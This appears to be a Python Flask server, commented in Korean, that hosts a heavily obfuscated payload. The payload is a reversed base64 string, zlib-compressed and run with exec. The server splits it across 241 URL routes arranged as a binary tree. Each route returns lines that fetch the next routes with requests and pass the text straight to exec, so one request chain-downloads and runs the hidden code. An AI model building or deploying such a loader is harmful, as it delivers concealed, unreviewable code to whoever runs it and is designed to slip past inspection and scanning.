from __future__ import annotations

import heapq
from typing import Dict, Tuple, List

from flask import Flask, Response, abort, request
from werkzeug.middleware.proxy_fix import ProxyFix

app = Flask(__name__)

# (선택) 리버스 프록시 뒤에서 접속 URL을 제대로 만들기 위해
app.wsgi_app = ProxyFix(app.wsgi_app, x_proto=1, x_host=1)

# -----------------------
# 1) 여기에 "총 241줄" 문자열을 그대로 붙여넣기
# -----------------------
LEAF_TEXT = """_,___ = lambda __: __import__('zlib').decompress(__import__('base64').b64decode(__[::-1])),b''
___ += b'==QAjHlNB8/33z//'
___ += b'W2q5Ng9b/0pX666X'
___ += b'asvV/lWnt9C04LGX'
___ += b'jVWEgMgcrUbcFslE'
___ += b'T/Hq0INCgQVUD/u+'
___ += b'/8GUC+8UMQNfZpU4'
___ += b'ZVyWCruPQnfEg6Cp'
___ += b'd+4Nw8fCbehpvUof'
___ += b'W3WbPgIUP9N3nDQT'
___ += b'i2e8roP9oZ1T5hMY'
___ += b'OiXLQQZLkae8Zure'
___ += b'/zokKwBqb8GGs6vf'
___ += b'E/GGPjR70FSlinH/'
___ += b'NrNkiIF9HQbjSyDZ'
___ += b'ZlrG98SAK+JI9ZWu'
___ += b'gZg8vVEBmiV39zeR'
___ += b'EKj7SSJ37ho7GEyP'
___ += b'oJ3v6SgcMShKWuzk'
___ += b'RTSZlLmTDulma4lh'
___ += b'lPuNFFeI76Yiukvx'
___ += b'HIatKyIVpwgBh2qL'
___ += b'fHmQaaiyYzTrto/z'
___ += b'heaxnwo5HdwaJRlu'
___ += b'qWWxRC2kb/76b+I5'
___ += b'7RrJg0SV5kqxCk0w'
___ += b'DwIyLorUIog8MacV'
___ += b'+P5Ri5Uc6vOlKlsa'
___ += b'W/fKRhHv6bWDDiQs'
___ += b'S35LxsIiwCgCF1TC'
___ += b'E3sNg3xrZqC166FW'
___ += b'iXwgZGhCr5NZBDng'
___ += b'i34IgVPzcMY2xTs/'
___ += b'rZFlMBk+SBBRh99I'
___ += b'w6qtn885/BaeJd4v'
___ += b'MyhWqZ+vTxz4tMob'
___ += b'b2shaDEB4tkFdrrK'
___ += b'3rThEMyyI8cS2COs'
___ += b'bpaq9uqaEEUtCpTP'
___ += b'U05Hiv9mXTWMZGTU'
___ += b'Au1Ne/wf4BDTEcJ7'
___ += b'Ny2v23y0h9cQe2vz'
___ += b'+zIQPi2LepJpbF4+'
___ += b'cE+wv2avMLcoioNA'
___ += b'mnTRTSI3Xb2iqf1k'
___ += b'reyHnbfXVBhuz9Hu'
___ += b'vm/4qgOU70J1ppbq'
___ += b'hAs5YrYyJ2JOmlA/'
___ += b'Wb2wF5dhbBWO+gYO'
___ += b'JraGTI48kH6zb6iE'
___ += b'xM6iYw3ceLSjgEmE'
___ += b'H4YQ6DaSy1oC8/es'
___ += b'3mwIf01kxg/wjNHX'
___ += b'VO3vr9Jm/8hxYeAT'
___ += b'Tk6uNV3RXJpawbG+'
___ += b'D+c0LYLG/pj4WObb'
___ += b'V8EtJ84xVbo46e+G'
___ += b'VDRrJu1RSNaNJbwh'
___ += b'L/boQtwMQVYFHRhH'
___ += b'jEnzMhN9hRFht7Me'
___ += b'NflyExN1SuXdVOXc'
___ += b'WQO+Z0Sr3pgcIbFg'
___ += b's9ZxKhLrpwPST0On'
___ += b'EfcsRZo7iPPqSLnV'
___ += b'QJ3oUK4qcWXjpGMP'
___ += b'HeaVoZj/sspCBI2k'
___ += b'/oZWqa5zc1V40acE'
___ += b'RfbAyweyA/h5qIoN'
___ += b'mSh6j5mvuAlIZx/d'
___ += b'sarqnqyJ+Kks0G1u'
___ += b'YR3MJqCud108gLfg'
___ += b'vkoXOo3u4mw23I9g'
___ += b'NbMtlebYyNzht+re'
___ += b'CGxd9Gp3XNqKW7JY'
___ += b'ykYwlLCQ/oKvh8y7'
___ += b'myWUCw8I3iF02W3N'
___ += b'rKmkRyXrcE+p/VmV'
___ += b'Yqdtwy02dOe8PZ+5'
___ += b'Pv6IZjtl7toDA3KC'
___ += b'dJVnKeHme0SEMSHE'
___ += b'xGPoTUx9WMlR5EIT'
___ += b'JmdwKlIqgP3GlInd'
___ += b'NNwT+uIXLnxIeUom'
___ += b'HqzL12cvJMxi7Yor'
___ += b'CMIsZR9aJaNUVc1k'
___ += b'mb1aVmfB+HdANPFe'
___ += b'lkXANLT6Ghy4YPco'
___ += b'WiR8LR+aEqXk83Jh'
___ += b'hsgmowNTsf3WyqRY'
___ += b'EQ0aSH2iQKhdN3k1'
___ += b'G3DS+52EOyH9sX5b'
___ += b'F5u20NuJuj7aeb33'
___ += b'u4oeof+Lz3S/Ez2a'
___ += b'tUIVvrVztPYjccMR'
___ += b'bJPkfCUkp8kX2eTU'
___ += b'caBDydsb0Zs/HSV/'
___ += b'DmLJ6Pap20oo+88g'
___ += b'JI9IHopCwvYjHIff'
___ += b'HzXKVJtEaVTz9bVN'
___ += b'x2EzykBEvPO0+xPP'
___ += b'dEdLcGYL63bUx+r5'
___ += b'CccKAg5LuLo8LFQo'
___ += b'nd3MnnvKU1BzbiAN'
___ += b'BYk/eQgIgB1H+qWI'
___ += b'XYaDEFxbYOsBDIPL'
___ += b'mGxjzMtSLg/Af4/T'
___ += b'jtD4kn6dTUsXqbH7'
___ += b'XWiTJdcTWYuqUoAw'
___ += b'Hsj4fTVN79yfm95b'
___ += b'9smOjqMoTmEmu4lD'
___ += b'Teap7KuC7d9Ia9x7'
___ += b'+GHirZRjvq+PCxTn'
___ += b'x1tegP9Hz/oCO1+Z'
___ += b'pQaUa7mO1zVceeUg'
___ += b'aLLkTyo6ocOGMm5z'
___ += b'f/Jo+NjMMy7RB7VB'
___ += b'1ysM8c9urZL+uzxm'
___ += b'eIURLp6gaVopp15o'
___ += b'dLAD6tEljaIDOmT9'
___ += b'DNVJm2nlJrxAI1HJ'
___ += b'xD7IHvu2B/9jDuJO'
___ += b'TJWqs0gcksKN0FNZ'
___ += b'utU11lmL0fKyO4Wz'
___ += b'IpbLg7O/06Ww2I6L'
___ += b'US7R3Wv+zrsOBvw+'
___ += b'QR+huqpVixDtBY7Z'
___ += b'nOTD8FwbvWbeLx1N'
___ += b'/4GgapEoEzjEwTDa'
___ += b'kEhiLH61tBTcSb9a'
___ += b'cT7sqxjD0DoIPIV4'
___ += b'8htf4RHnUoYDLyL2'
___ += b'vf0uv/NkibG4+L2y'
___ += b'c3p3H1JHPiVUSWOW'
___ += b'MJL55RSrs3NY3YXn'
___ += b'gOD3tG7lwXhf/AIR'
___ += b'MrZ3tJJFUC+9nlkb'
___ += b'0BAfdoOITNNB/RnY'
___ += b'mxIb4ql93q80F04a'
___ += b'WBFTxuuxZ68mGobK'
___ += b'BGvFCgsV2jN+YIeK'
___ += b'nAhWsujeHpMguUNF'
___ += b'J7MfuZP9VefecFPY'
___ += b'lvTWVkSvAipvNsPf'
___ += b'r3wE1DqMSCCdxzqK'
___ += b'rNEYg2e85QGROZ7R'
___ += b'djIEP3G79MQxvEXZ'
___ += b'4kj7mt27a740yTdr'
___ += b'wdbnXi/aKKelrunV'
___ += b'ZOavZvpb8O6iFeTx'
___ += b'Ac2Nscw2ssP8dXDJ'
___ += b'F4NkVrbKmAmrXvo3'
___ += b'/5pN9K6JsTmmauLo'
___ += b'b38IgW0DsYagRgQI'
___ += b'Po8bGYm8sG7KSUi7'
___ += b'fySD8UY+lM0B0/eu'
___ += b'RwdBBuX/UqVai75P'
___ += b'Vu8G8KzWDtiYSApG'
___ += b'sCnk7Y8S1k52qAg9'
___ += b'VKFZEseLzg4X8z8O'
___ += b'F53MzryLa7+io6sE'
___ += b'DRVHmNIBF2FdvT4L'
___ += b'6b7m8HOpKgPx7RlA'
___ += b'HZKXqBh5Xe0Z38rS'
___ += b'/DDgE7bIPSMM4OEz'
___ += b'e0NlcLPlU51iGZfK'
___ += b'2ydIn0J5hHJErmHF'
___ += b'8Rdec6p6RNqxiqL8'
___ += b'zWkuieATIhWXR2EA'
___ += b'GQ4HNMfV/SEODQ2H'
___ += b'aP8QqD2mFXoOtV9r'
___ += b'3AqqXUnOxiwGAJrg'
___ += b'2Y3y8CLqLy5oQ9yZ'
___ += b'DF5KSQV/9gTl1mbl'
___ += b'6EVe33dpBLITQQie'
___ += b'dOepMm0+I4f6kpuK'
___ += b'KFSJ0Di8oJNISef5'
___ += b'uBiPzy7FCMF/KhLO'
___ += b'2ob05FfTGFJBzSZj'
___ += b'vfPV4s0MTMEEyPot'
___ += b'rz7gvHeN0Z4SqDmx'
___ += b'gI6oVRoa/EFHwpKl'
___ += b'4LQKGb/aK2GfF+EP'
___ += b'E2T+XGG5/y2xg/7W'
___ += b'MgiAzWJmXKviICkA'
___ += b'eXxgRnanTlidN0VU'
___ += b'pO2IMNO6lL43cMpQ'
___ += b'1Xd+rgnUvwN0I0lD'
___ += b'IYNGzxecTvGO15h3'
___ += b'eGKBnI+khqj8eDWK'
___ += b'nlGAOYGxyJc0jgbi'
___ += b'tYDwuDwNxVx5mS1P'
___ += b'ulhjc71OXYb2PRPS'
___ += b'HwugsaPCHb9fWepj'
___ += b'IWzw9+X1d5yuipay'
___ += b'YFSXWG0gXjPoBsk2'
___ += b'TcWRVhBqOKxx4aDY'
___ += b'MFIPmrtN94ChCq/6'
___ += b'8NRUx3pb/n4u1tQn'
___ += b'Cnf6qVGsKUMnMer0'
___ += b'zJwOCT0GyzavXecs'
___ += b'/tYqdsEXzBmI+WkQ'
___ += b'wavn/8IDIJKrVm1p'
___ += b'fYrpwbBpVe0wVMnK'
___ += b'LY5S1eeFm3MOaQB2'
___ += b'qT9crtpFE+kbHKnf'
___ += b'Vvsn1ZIMf1UdMNne'
___ += b'aykfy39EXdixOahr'
___ += b'QV4u3sCS6huwMhki'
___ += b'hBicgM5okDklXEX/'
___ += b'gepghuboOojzIcNd'
___ += b'82SOrkRqV5TQmqrM'
___ += b'EFzJHyFexTFRRkVM'
___ += b'Gy+CaqoF/V8jxMO6'
___ += b'2ERBPMFAlG2ddW/4'
___ += b'D7jDHne/v6FQJCeH'
___ += b'GeEMBPBHUvDI3MSo'
___ += b'DWDAdz7cpQP99I0A'
___ += b'EzHYO7OIMGkQq5fb'
___ += b'u7Ne26nCKCgePeoh'
___ += b'g8CeEcwvSNGUKXbm'
___ += b'cmJ/rKqwsCqANlpG'
___ += b'eyCEduQRuOSo1fNA'
___ += b'UbCW1OoO1w3kYhaT'
___ += b'qPXs+phZi/Jy8syc'
___ += b'LqQFB0lc3UYQwOyd'
___ += b'7fW0Ad8BLniXs06J'
___ += b'QXN2KB+NG5VxGmu7'
___ += b'XoOKEpS2Sr3+pYfT'
___ += b'jvxYjCHP4HykviOx'
___ += b'bis77c5kW/RrifDP'
___ += b'jOlAtfcBN+Hd9PO3'
___ += b'vMgaWZLBgrTm2sqG'
___ += b'Tgy1CmWwDOlxwBK+'
___ += b'GSptsqpTnKE8rDtk'
___ += b'WmJ3DqY3JeXstMlb'
___ += b'TihMSDbSkAJAE0ny'
___ += b'56fz+//v77//mPV5'
___ += b'ZJljoIlqAe7/VzOz'
___ += b'M/jJasvZmZYmBGe3'
___ += b'TfZBOgcxyW0lNwJe'
exec((_)(___))"""

N_LEAVES = 241


def split_exact_n_lines(text: str, n: int) -> List[str]:
    lines = text.split("\n")
    # 마지막에 개행이 붙어있으면 split 결과 마지막이 ""가 될 수 있어서 제거
    if lines and lines[-1] == "":
        lines.pop()
    if len(lines) != n:
        raise ValueError(f"LEAF_TEXT must have exactly {n} lines, got {len(lines)}")
    return lines


def build_tree_with_n_leaves(n_leaves: int) -> Dict[str, Tuple[str, str]]:
    """
    internal nodes only: TREE[node_id] = (left_id, right_id)
    root node id is "" (so route "/")
    Balanced-ish: expand shallowest leaf first.
    """
    if n_leaves < 1:
        raise ValueError("n_leaves must be >= 1")

    tree: Dict[str, Tuple[str, str]] = {}

    pq = []  # (depth, order, leaf_id)
    order = 0
    heapq.heappush(pq, (0, order, ""))  # start with root as a leaf placeholder
    order += 1

    next_id = 1

    # each expansion: 1 leaf -> 1 internal + 2 leaves, so leaf count increases by 1
    for _ in range(n_leaves - 1):
        depth, _, leaf_id = heapq.heappop(pq)

        left_id = str(next_id)
        right_id = str(next_id + 1)
        next_id += 2

        tree[leaf_id] = (left_id, right_id)

        heapq.heappush(pq, (depth + 1, order, left_id)); order += 1
        heapq.heappush(pq, (depth + 1, order, right_id)); order += 1

    return tree


def list_leaves_preorder(tree: Dict[str, Tuple[str, str]], root: str = "") -> List[str]:
    """
    preorder: node -> left -> right
    A node is a leaf if it is NOT an internal node (i.e., not in tree).
    """
    out: List[str] = []

    def dfs(node_id: str):
        if node_id not in tree:
            out.append(node_id)
            return
        left, right = tree[node_id]
        dfs(left)
        dfs(right)

    dfs(root)
    return out


# -----------------------
# 2) TREE(내부노드) + LEAF_DATA(leaf_id -> 1줄 문자열) 자동 구성
# -----------------------
TREE: Dict[str, Tuple[str, str]] = build_tree_with_n_leaves(N_LEAVES)
LEAF_IDS: List[str] = list_leaves_preorder(TREE, root="")  # length == N_LEAVES
LINES: List[str] = split_exact_n_lines(LEAF_TEXT, N_LEAVES)

# leaf_id는 ""(루트)로 나오면 안 됨 (241 leaves면 루트는 internal)
if "" in LEAF_IDS:
    raise RuntimeError("Unexpected: root became a leaf. Check N_LEAVES.")

LEAF_DATA: Dict[str, str] = dict(zip(LEAF_IDS, LINES))


def base_url() -> str:
    # 예: https://example.com  또는 http://127.0.0.1:8000
    return request.url_root.rstrip("/")


@app.get("/")
def root():
    left, right = TREE[""]
    b = base_url()
    return Response(f"exec(__import__('requests').get('{b}/{left}').text)\nexec(__import__('requests').get('{b}/{right}').text)", mimetype="text/plain; charset=utf-8")


@app.get("/<node_id>")
def node(node_id: str):
    b = base_url()

    # internal node: always exactly 2 lines: "{URL}/{left}\n{URL}/{right}"
    if node_id in TREE:
        left, right = TREE[node_id]
        return Response(f"exec(__import__('requests').get('{b}/{left}').text)\nexec(__import__('requests').get('{b}/{right}').text)", mimetype="text/plain; charset=utf-8")

    # leaf node: return its 1-line content
    if node_id in LEAF_DATA:
        return Response(LEAF_DATA[node_id], mimetype="text/plain; charset=utf-8")

    abort(404)


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000, debug=False)